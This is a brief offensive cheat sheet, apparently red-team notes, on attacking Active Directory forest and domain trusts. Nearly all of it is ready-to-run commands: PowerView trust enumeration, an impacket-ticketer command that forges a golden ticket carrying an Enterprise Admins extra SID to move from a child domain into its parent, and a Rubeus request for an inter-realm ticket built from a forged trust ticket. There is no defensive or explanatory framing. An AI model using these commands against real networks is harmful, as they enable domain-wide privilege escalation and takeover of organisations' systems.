# Forest & Trust Attacks

```powershell
# Map trusts
Get-DomainTrust -SearchBase "DC=corp,DC=local"
Get-ForestTrust

# SID History injection (cross-forest if SID filtering disabled)
# ExtraSids in golden ticket → admin in trusted forest
impacket-ticketer -nthash <krbtgt> -domain-sid <child-SID> \
  -extra-sid S-1-5-21-<parent>-519 -domain child.corp.local Administrator

# Trust ticket forging (inter-realm TGT)
Rubeus.exe asktgs /service:krbtgt/parent.local /ticket:trust-ticket.kirbi
```

---
